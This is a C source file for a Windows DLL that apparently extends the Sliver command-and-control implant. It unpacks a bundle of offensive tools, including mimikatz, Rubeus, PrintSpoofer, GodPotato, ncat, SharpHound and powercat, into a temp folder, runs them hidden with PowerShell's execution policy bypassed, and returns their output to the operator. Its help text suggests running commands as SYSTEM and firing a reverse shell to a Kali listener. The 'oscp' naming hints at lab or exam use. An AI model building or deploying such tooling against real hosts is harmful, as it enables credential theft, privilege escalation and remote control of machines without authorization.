#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

typedef int (__stdcall *sliver_output)(char *, int);
static HMODULE self_module;

BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) self_module = instance;
    return TRUE;
}

enum tool_kind { TOOL_EXE, TOOL_PS1, TOOL_BAT };
struct tool { const char *name; const wchar_t *file; enum tool_kind kind; };

#ifdef TOOLBOX_SIFT
static const struct tool tools[] = {
    {"oscp-sift", L"sift.exe", TOOL_EXE},
};
static const wchar_t *stage_name = L"oscp-sift-1.0.1";
#else
static const struct tool tools[] = {
    {"oscp-godpotato", L"GodPotato-NET4.exe", TOOL_EXE},
    {"oscp-mimikatz", L"mimikatz.exe", TOOL_EXE},
    {"oscp-ncat", L"ncat.exe", TOOL_EXE},
    {"oscp-printspoofer", L"PrintSpoofer64.exe", TOOL_EXE},
    {"oscp-rubeus", L"Rubeus.exe", TOOL_EXE},
    {"oscp-sharpdpapi", L"SharpDPAPI.exe", TOOL_EXE},
    {"oscp-sharpgpoabuse", L"SharpGPOAbuse.exe", TOOL_EXE},
    {"oscp-sharphound", L"SharpHound.exe", TOOL_EXE},
    {"oscp-snaffler", L"Snaffler.exe", TOOL_EXE},
    {"oscp-winpeas", L"winPEASany.exe", TOOL_EXE},
    {"oscp-winpeas-bat", L"winPEAS.bat", TOOL_BAT},
    {"oscp-powerup", L"PowerUp-CLI.ps1", TOOL_PS1},
    {"oscp-privesccheck", L"PrivescCheck-CLI.ps1", TOOL_PS1},
    {"oscp-conpty", L"ConPty-CLI.ps1", TOOL_PS1},
    {"oscp-powercat", L"Powercat-CLI.ps1", TOOL_PS1},
    {"oscp-snaffler-color", L"SnafflerColor-CLI.ps1", TOOL_PS1},
};
static const wchar_t *stage_name = L"oscp-win-tools-1.0.1";
#endif

#ifdef TOOLBOX_SIFT
#define OUTPUT_CMD "oscp-sift-output"
#define STATUS_CMD "oscp-sift-status"
#define DEFAULT_TOOL "oscp-sift"
#else
#define OUTPUT_CMD "oscp-tool-output"
#define STATUS_CMD "oscp-tool-status"
#define DEFAULT_TOOL "oscp-printspoofer"
#endif

/* After launching a tool, wait up to this long for it to finish. If it does,
 * its output is shown inline (fast tools like printspoofer/godpotato). If it
 * is still running (winpeas, snaffler), fall back to the background model.
 * Overridable at compile time (e.g. tests build with a short wait). */
#ifndef AUTO_WAIT_MS
#define AUTO_WAIT_MS 10000
#endif

static int emit(sliver_output cb, const char *message) {
    if (cb && message) cb((char *)message, (int)strlen(message));
    return 0;
}

static int path_join(wchar_t *out, size_t cap, const wchar_t *dir, const wchar_t *leaf) {
    int n = swprintf(out, cap, L"%ls\\%ls", dir, leaf);
    return n > 0 && (size_t)n < cap;
}

static int stage_dir(wchar_t *out, size_t cap) {
    wchar_t temp[MAX_PATH * 2];
    DWORD n = GetTempPathW((DWORD)(sizeof(temp) / sizeof(temp[0])), temp);
    if (!n || n >= sizeof(temp) / sizeof(temp[0])) return 0;
    int count = swprintf(out, cap, L"%ls%ls", temp, stage_name);
    return count > 0 && (size_t)count < cap;
}

static int write_resource(const wchar_t *path, sliver_output cb) {
    HRSRC resource = FindResourceW(self_module, MAKEINTRESOURCEW(1), MAKEINTRESOURCEW(10));
    if (!resource) return emit(cb, "ERROR: tool resource missing\n");
    DWORD length = SizeofResource(self_module, resource);
    HGLOBAL loaded = LoadResource(self_module, resource);
    const void *data = loaded ? LockResource(loaded) : NULL;
    if (!data || !length) return emit(cb, "ERROR: tool resource empty\n");
    HANDLE file = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return emit(cb, "ERROR: cannot write tool resource\n");
    DWORD written = 0;
    BOOL ok = WriteFile(file, data, length, &written, NULL);
    CloseHandle(file);
    if (!ok || written != length) {
        DeleteFileW(path);
        return emit(cb, "ERROR: incomplete tool resource write\n");
    }
    return 1;
}

static int wait_process(const wchar_t *application, wchar_t *command, DWORD timeout, sliver_output cb) {
    STARTUPINFOW startup = {0};
    PROCESS_INFORMATION process = {0};
    startup.cb = sizeof(startup);
    if (!CreateProcessW(application, command, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                        NULL, NULL, &startup, &process)) {
        char output[120];
        snprintf(output, sizeof(output), "ERROR: staging process failed (%lu)\n", (unsigned long)GetLastError());
        return emit(cb, output);
    }
    CloseHandle(process.hThread);
    DWORD wait = WaitForSingleObject(process.hProcess, timeout);
    DWORD code = 1;
    if (wait != WAIT_OBJECT_0 || !GetExitCodeProcess(process.hProcess, &code) || code != 0) {
        CloseHandle(process.hProcess);
        return emit(cb, "ERROR: tool extraction failed or timed out\n");
    }
    CloseHandle(process.hProcess);
    return 1;
}

static int ensure_staged(wchar_t *dir, size_t cap, sliver_output cb) {
    if (!stage_dir(dir, cap)) return emit(cb, "ERROR: temporary path too long\n");
    if (!CreateDirectoryW(dir, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
        return emit(cb, "ERROR: cannot create tool directory\n");
    wchar_t sentinel[MAX_PATH * 4];
#ifdef TOOLBOX_SIFT
    if (!path_join(sentinel, sizeof(sentinel)/sizeof(sentinel[0]), dir, L"sift.exe"))
        return emit(cb, "ERROR: tool path too long\n");
    if (GetFileAttributesW(sentinel) != INVALID_FILE_ATTRIBUTES) return 1;
    return write_resource(sentinel, cb);
#else
    if (!path_join(sentinel, sizeof(sentinel)/sizeof(sentinel[0]), dir, L".complete"))
        return emit(cb, "ERROR: tool path too long\n");
    if (GetFileAttributesW(sentinel) != INVALID_FILE_ATTRIBUTES) return 1;
    wchar_t archive[MAX_PATH * 4];
    if (!path_join(archive, sizeof(archive)/sizeof(archive[0]), dir, L"toolkit.zip"))
        return emit(cb, "ERROR: archive path too long\n");
    if (!write_resource(archive, cb)) return 0;
    wchar_t command[8192];
    int count = swprintf(command, sizeof(command)/sizeof(command[0]),
        L"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"Expand-Archive -LiteralPath '%ls' -DestinationPath '%ls' -Force\"",
        archive, dir);
    if (count < 0 || count >= (int)(sizeof(command)/sizeof(command[0])))
        return emit(cb, "ERROR: extraction command too long\n");
    if (!wait_process(NULL, command, 120000, cb)) return 0;
    wchar_t check[MAX_PATH * 4];
    if (!path_join(check, sizeof(check)/sizeof(check[0]), dir, L"PrintSpoofer64.exe") ||
        GetFileAttributesW(check) == INVALID_FILE_ATTRIBUTES)
        return emit(cb, "ERROR: tool extraction incomplete\n");
    HANDLE marker = CreateFileW(sentinel, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (marker == INVALID_HANDLE_VALUE) return emit(cb, "ERROR: cannot mark extraction complete\n");
    CloseHandle(marker);
    return 1;
#endif
}

static void human_size(unsigned long long bytes, char *out, size_t cap) {
    if (bytes >= 1048576ULL) snprintf(out, cap, "%.1f MB", (double)bytes / 1048576.0);
    else if (bytes >= 1024ULL) snprintf(out, cap, "%.1f KB", (double)bytes / 1024.0);
    else snprintf(out, cap, "%llu B", bytes);
}

/* Remember the most recently launched tool so oscp-tool-output with no
 * argument can default to it. */
static void write_last(const wchar_t *dir, const char *name) {
    wchar_t path[MAX_PATH * 4];
    if (swprintf(path, sizeof(path)/sizeof(path[0]), L"%ls\\.last", dir) <= 0) return;
    HANDLE h = CreateFileW(path, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD w = 0; WriteFile(h, name, (DWORD)strlen(name), &w, NULL);
    CloseHandle(h);
}

static int read_last(char *out, size_t cap) {
    wchar_t dir[MAX_PATH * 4], path[MAX_PATH * 4];
    if (!stage_dir(dir, sizeof(dir)/sizeof(dir[0])) ||
        swprintf(path, sizeof(path)/sizeof(path[0]), L"%ls\\.last", dir) <= 0) return 0;
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    DWORD r = 0; BOOL ok = ReadFile(h, out, (DWORD)(cap - 1), &r, NULL);
    CloseHandle(h);
    if (!ok || !r) return 0;
    out[r] = 0;
    size_t len = strlen(out);
    while (len && (out[len-1] == ' ' || out[len-1] == '\r' || out[len-1] == '\n')) out[--len] = 0;
    return len > 0;
}

/* Determine a tool's current state (RUNNING/FINISHED/UNTRACKED/NOT_STARTED/
 * UNKNOWN) and its pid and captured-byte count. */
static const char *probe_status(size_t index, unsigned long *pid_out, unsigned long long *bytes_out) {
    unsigned long pid = 0;
    unsigned long long bytes = 0;
    const char *status = "NOT_STARTED";
    wchar_t dir[MAX_PATH * 4], log_path[MAX_PATH * 4], state_path[MAX_PATH * 4];
    if (stage_dir(dir, sizeof(dir)/sizeof(dir[0])) &&
        swprintf(log_path, sizeof(log_path)/sizeof(log_path[0]), L"%ls\\%hs.log", dir, tools[index].name) > 0 &&
        swprintf(state_path, sizeof(state_path)/sizeof(state_path[0]), L"%ls\\%hs.state", dir, tools[index].name) > 0) {
        WIN32_FILE_ATTRIBUTE_DATA attrs;
        if (GetFileAttributesExW(log_path, GetFileExInfoStandard, &attrs)) {
            bytes = ((unsigned long long)attrs.nFileSizeHigh << 32) | attrs.nFileSizeLow;
            status = "UNTRACKED";
        }
        HANDLE state = CreateFileW(state_path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                   NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (state != INVALID_HANDLE_VALUE) {
            char record[100] = {0}; DWORD read = 0; unsigned long long stamp = 0;
            BOOL ok = ReadFile(state, record, sizeof(record)-1, &read, NULL);
            CloseHandle(state);
            if (ok && sscanf(record, "%lu %llu", &pid, &stamp) == 2) {
                HANDLE process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | SYNCHRONIZE, FALSE, (DWORD)pid);
                if (process) {
                    FILETIME created, exited, kernel, user;
                    unsigned long long actual = 0;
                    if (GetProcessTimes(process, &created, &exited, &kernel, &user))
                        actual = ((unsigned long long)created.dwHighDateTime << 32) | created.dwLowDateTime;
                    if (actual == stamp) {
                        DWORD wait = WaitForSingleObject(process, 0);
                        status = wait == WAIT_TIMEOUT ? "RUNNING" : wait == WAIT_OBJECT_0 ? "FINISHED" : "UNKNOWN";
                    } else status = "FINISHED";
                    CloseHandle(process);
                } else status = GetLastError() == ERROR_ACCESS_DENIED ? "UNKNOWN" : "FINISHED";
            } else status = "UNKNOWN";
        }
    }
    if (pid_out) *pid_out = pid;
    if (bytes_out) *bytes_out = bytes;
    return status;
}

/* Emit a tool's captured log (last 256 KiB), preceded by an optional header. */
static int emit_log(size_t index, const char *header, sliver_output cb) {
    wchar_t dir[MAX_PATH * 4], log_path[MAX_PATH * 4], log_name[128];
    if (!stage_dir(dir, sizeof(dir)/sizeof(dir[0])) ||
        swprintf(log_name, sizeof(log_name)/sizeof(log_name[0]), L"%hs.log", tools[index].name) < 0 ||
        !path_join(log_path, sizeof(log_path)/sizeof(log_path[0]), dir, log_name))
        return emit(cb, "ERROR: log path unavailable\n");
    if (header) emit(cb, header);
    HANDLE file = CreateFileW(log_path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                              NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return emit(cb, "[no output file yet]\n");
    LARGE_INTEGER length;
    if (!GetFileSizeEx(file, &length)) { CloseHandle(file); return emit(cb, "ERROR: cannot read output size\n"); }
    const DWORD max_bytes = 262144;
    const char *notice = "[showing last 256 KiB]\n";
    size_t prefix = 0;
    if (length.QuadPart > max_bytes) {
        LARGE_INTEGER offset; offset.QuadPart = -((LONGLONG)max_bytes);
        if (!SetFilePointerEx(file, offset, NULL, FILE_END)) {
            CloseHandle(file); return emit(cb, "ERROR: cannot seek output\n");
        }
        prefix = strlen(notice);
    }
    char *buffer = (char *)malloc(max_bytes + prefix);
    if (!buffer) { CloseHandle(file); return emit(cb, "ERROR: out of memory\n"); }
    if (prefix) memcpy(buffer, notice, prefix);
    DWORD read = 0;
    BOOL ok = ReadFile(file, buffer + prefix, max_bytes, &read, NULL);
    CloseHandle(file);
    if (ok && read && cb) cb(buffer, (int)(prefix + read));
    if (ok && !read) emit(cb, "[no output captured yet]\n");
    if (!ok) emit(cb, "ERROR: reading output failed\n");
    free(buffer);
    return 0;
}

/* Tools whose "-i"/"--interactive" flag asks the tool itself to attach a new
 * process to the caller's console for live interaction. run_tool() always
 * launches with CREATE_NO_WINDOW and redirects stdio to NUL/a log file, so
 * there is never a console for that flag to attach to: the child starts,
 * the interactive flag's own capture path never runs, and nothing reaches
 * the log either. Rather than report a misleading STARTED/pid, flag it. */
static int has_interactive_console_flag(const char *tool_name, const char *input) {
    if (strcmp(tool_name, "oscp-printspoofer") != 0) return 0;
    const char *p = input;
    while (*p) {
        while (*p == ' ' || *p == '\t') p++;
        if (!*p) break;
        /* Only consider top-level tokens: a quoted region (e.g. the value of
         * -c "...") may legitimately contain "-i" and must not match. */
        if (*p == '"') {
            p++;
            while (*p && *p != '"') p++;
            if (*p == '"') p++;
            continue;
        }
        const char *start = p;
        while (*p && *p != ' ' && *p != '\t' && *p != '"') p++;
        size_t len = (size_t)(p - start);
        if ((len == 2 && strncmp(start, "-i", 2) == 0) ||
            (len == 13 && strncmp(start, "--interactive", 13) == 0))
            return 1;
    }
    return 0;
}

static int run_tool(size_t index, char *args, uint32_t size, sliver_output cb) {
    if (index >= sizeof(tools)/sizeof(tools[0])) return emit(cb, "ERROR: unknown tool\n");
    if (size > 4096) return emit(cb, "ERROR: arguments too long\n");
    char input[4097] = {0};
    if (args && size) memcpy(input, args, size);
    if (has_interactive_console_flag(tools[index].name, input)) {
        return emit(cb,
            "ERROR: -i/--interactive needs a real console to attach to, but this "
            "extension runs tools headless, so interactive mode is unavailable.\n"
            "Run the command as SYSTEM non-interactively instead. PrintSpoofer "
            "does not echo the launched program's output, so either redirect it "
            "to a file and read that back:\n"
            "  oscp-printspoofer -- '-c \"cmd /c whoami > C:\\Windows\\Temp\\o.txt\"'   (then: cat C:\\Windows\\Temp\\o.txt)\n"
            "or fire a callback shell to a listener on your Kali box:\n"
            "  oscp-printspoofer -- '-c \".\\rev.exe\"'   (relative paths resolve in the session's current directory)\n");
    }
    wchar_t wide_args[4097] = {0};
    if (size && !MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, input, -1, wide_args, 4097))
        return emit(cb, "ERROR: argument encoding invalid\n");
    wchar_t dir[MAX_PATH * 4];
    if (!ensure_staged(dir, sizeof(dir)/sizeof(dir[0]), cb)) return 0;
    wchar_t file[MAX_PATH * 4], log_path[MAX_PATH * 4], log_name[128];
    if (!path_join(file, sizeof(file)/sizeof(file[0]), dir, tools[index].file))
        return emit(cb, "ERROR: executable path too long\n");
    if (swprintf(log_name, sizeof(log_name)/sizeof(log_name[0]), L"%hs.log", tools[index].name) < 0 ||
        !path_join(log_path, sizeof(log_path)/sizeof(log_path[0]), dir, log_name))
        return emit(cb, "ERROR: log path too long\n");
    const wchar_t *application = file;
    wchar_t command[8192];
    int count;
    switch (tools[index].kind) {
        case TOOL_PS1:
            application = NULL;
            count = swprintf(command, sizeof(command)/sizeof(command[0]),
                L"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File \"%ls\" %ls", file, wide_args);
            break;
        case TOOL_BAT:
            application = NULL;
            count = swprintf(command, sizeof(command)/sizeof(command[0]), L"cmd.exe /d /c \"\"%ls\" %ls\"", file, wide_args);
            break;
        default:
            count = swprintf(command, sizeof(command)/sizeof(command[0]), L"\"%ls\" %ls", file, wide_args);
    }
    if (count < 0 || count >= (int)(sizeof(command)/sizeof(command[0])))
        return emit(cb, "ERROR: execution command too long\n");

    SECURITY_ATTRIBUTES attrs = {sizeof(attrs), NULL, TRUE};
    HANDLE log = CreateFileW(log_path, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                             &attrs, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    HANDLE null_input = CreateFileW(L"NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                    &attrs, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (log == INVALID_HANDLE_VALUE || null_input == INVALID_HANDLE_VALUE) {
        if (log != INVALID_HANDLE_VALUE) CloseHandle(log);
        if (null_input != INVALID_HANDLE_VALUE) CloseHandle(null_input);
        return emit(cb, "ERROR: cannot open process output\n");
    }
    STARTUPINFOW startup = {0};
    PROCESS_INFORMATION process = {0};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESTDHANDLES;
    startup.hStdInput = null_input;
    startup.hStdOutput = log;
    startup.hStdError = log;
    /* lpCurrentDirectory = NULL: run in the implant's current directory (what
     * Sliver's `cd`/`pwd` show) rather than the staging folder, so relative
     * paths like ".\backdoor.exe" resolve where the operator expects. The tool
     * exe itself is launched by absolute path, and the bundled script wrappers
     * locate their files via $PSScriptRoot, so neither needs the staging cwd. */
    BOOL ok = CreateProcessW(application, command, NULL, NULL, TRUE, CREATE_NO_WINDOW,
                             NULL, NULL, &startup, &process);
    CloseHandle(null_input);
    CloseHandle(log);
    if (!ok) {
        char output[160];
        snprintf(output, sizeof(output), "ERROR: tool launch failed (%lu)\n", (unsigned long)GetLastError());
        return emit(cb, output);
    }
    wchar_t state_path[MAX_PATH * 4];
    if (swprintf(state_path, sizeof(state_path)/sizeof(state_path[0]), L"%ls\\%hs.state", dir, tools[index].name) > 0) {
        FILETIME created, exited, kernel, user;
        if (GetProcessTimes(process.hProcess, &created, &exited, &kernel, &user)) {
            unsigned long long stamp = ((unsigned long long)created.dwHighDateTime << 32) | created.dwLowDateTime;
            HANDLE state = CreateFileW(state_path, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                       NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
            if (state != INVALID_HANDLE_VALUE) {
                char record[100];
                int n = snprintf(record, sizeof(record), "%lu %llu\n", (unsigned long)process.dwProcessId, stamp);
                DWORD written = 0;
                if (n > 0) WriteFile(state, record, (DWORD)n, &written, NULL);
                CloseHandle(state);
            }
        }
    }
    write_last(dir, tools[index].name);
    unsigned long pid = process.dwProcessId;
    DWORD waited = WaitForSingleObject(process.hProcess, AUTO_WAIT_MS);
    DWORD code = 0;
    BOOL have_code = waited == WAIT_OBJECT_0 && GetExitCodeProcess(process.hProcess, &code);
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    if (waited == WAIT_OBJECT_0) {
        char header[200];
        if (have_code)
            snprintf(header, sizeof(header), "=== %s - finished (exit %lu) ===\n", tools[index].name, (unsigned long)code);
        else
            snprintf(header, sizeof(header), "=== %s - finished ===\n", tools[index].name);
        return emit_log(index, header, cb);
    }
    char output[400];
    snprintf(output, sizeof(output),
        "%s is still running (pid=%lu).\n"
        "  Show output when ready:  " OUTPUT_CMD "\n"
        "  Check progress:          " STATUS_CMD "\n",
        tools[index].name, pid);
    return emit(cb, output);
}

static void status_one(size_t index, char *message, size_t cap) {
    unsigned long pid = 0;
    unsigned long long bytes = 0;
    const char *status = probe_status(index, &pid, &bytes);
    char size_text[32];
    human_size(bytes, size_text, sizeof(size_text));
    if (pid)
        snprintf(message, cap, "  %-20s %-11s pid=%-6lu %s\n", tools[index].name, status, pid, size_text);
    else
        snprintf(message, cap, "  %-20s %-11s\n", tools[index].name, status);
}

static int status_tool(char *args, uint32_t size, sliver_output cb) {
    if (size > 100) return emit(cb, "ERROR: tool name too long\n");
    if (args && size) {
        char name[101] = {0}; memcpy(name, args, size);
        size_t len = strlen(name);
        while (len && (name[len-1] == ' ' || name[len-1] == '\r' || name[len-1] == '\n')) name[--len] = 0;
        for (size_t i = 0; i < sizeof(tools)/sizeof(tools[0]); i++)
            if (strcmp(name, tools[i].name) == 0) {
                char message[4600]; status_one(i, message, sizeof(message));
                return emit(cb, message);
            }
        return emit(cb, "ERROR: unknown tool name\n");
    }
    char listing[16384] = {0};
    const char *head = "  Tool                 Status      Details\n";
    size_t used = strlen(head);
    memcpy(listing, head, used);
    for (size_t i = 0; i < sizeof(tools)/sizeof(tools[0]); i++) {
        char line[4600]; status_one(i, line, sizeof(line));
        size_t length = strlen(line);
        if (used + length >= sizeof(listing)) break;
        memcpy(listing + used, line, length);
        used += length;
    }
    return emit(cb, listing);
}

static int output_tool(char *args, uint32_t size, sliver_output cb) {
    if (size > 100) return emit(cb, "ERROR: tool name too long\n");
    char name[101] = {0};
    if (args && size) {
        memcpy(name, args, size);
        size_t len = strlen(name);
        while (len && (name[len - 1] == ' ' || name[len - 1] == '\r' || name[len - 1] == '\n')) name[--len] = 0;
    }
    if (!name[0] && !read_last(name, sizeof(name)))
        return emit(cb, "ERROR: no tool has been run yet; name one, e.g. " OUTPUT_CMD " " DEFAULT_TOOL "\n");
    size_t i;
    for (i = 0; i < sizeof(tools)/sizeof(tools[0]); i++)
        if (strcmp(name, tools[i].name) == 0) break;
    if (i == sizeof(tools)/sizeof(tools[0])) return emit(cb, "ERROR: unknown tool name\n");
    unsigned long pid = 0;
    unsigned long long bytes = 0;
    const char *status = probe_status(i, &pid, &bytes);
    char size_text[32];
    human_size(bytes, size_text, sizeof(size_text));
    char header[200];
    if (pid)
        snprintf(header, sizeof(header), "=== %s - %s (pid=%lu, %s) ===\n", tools[i].name, status, pid, size_text);
    else
        snprintf(header, sizeof(header), "=== %s - %s (%s) ===\n", tools[i].name, status, size_text);
    return emit_log(i, header, cb);
}

#ifdef TOOLBOX_SIFT
__declspec(dllexport) int __stdcall OsCpSift(char *a, uint32_t s, sliver_output c) { return run_tool(0,a,s,c); }
__declspec(dllexport) int __stdcall OsCpSiftOutput(char *a, uint32_t s, sliver_output c) { return output_tool(a,s,c); }
__declspec(dllexport) int __stdcall OsCpSiftStatus(char *a, uint32_t s, sliver_output c) { return status_tool(a,s,c); }
#else
#define EXPORT_TOOL(symbol, index) __declspec(dllexport) int __stdcall symbol(char *a, uint32_t s, sliver_output c) { return run_tool(index,a,s,c); }
EXPORT_TOOL(OsCpGodPotato, 0)
EXPORT_TOOL(OsCpMimikatz, 1)
EXPORT_TOOL(OsCpNcat, 2)
EXPORT_TOOL(OsCpPrintSpoofer, 3)
EXPORT_TOOL(OsCpRubeus, 4)
EXPORT_TOOL(OsCpSharpDPAPI, 5)
EXPORT_TOOL(OsCpSharpGPOAbuse, 6)
EXPORT_TOOL(OsCpSharpHound, 7)
EXPORT_TOOL(OsCpSnaffler, 8)
EXPORT_TOOL(OsCpWinPEAS, 9)
EXPORT_TOOL(OsCpWinPEASBat, 10)
EXPORT_TOOL(OsCpPowerUp, 11)
EXPORT_TOOL(OsCpPrivescCheck, 12)
EXPORT_TOOL(OsCpConPty, 13)
EXPORT_TOOL(OsCpPowercat, 14)
EXPORT_TOOL(OsCpSnafflerColor, 15)
__declspec(dllexport) int __stdcall OsCpToolOutput(char *a, uint32_t s, sliver_output c) { return output_tool(a,s,c); }
__declspec(dllexport) int __stdcall OsCpToolStatus(char *a, uint32_t s, sliver_output c) { return status_tool(a,s,c); }
#endif
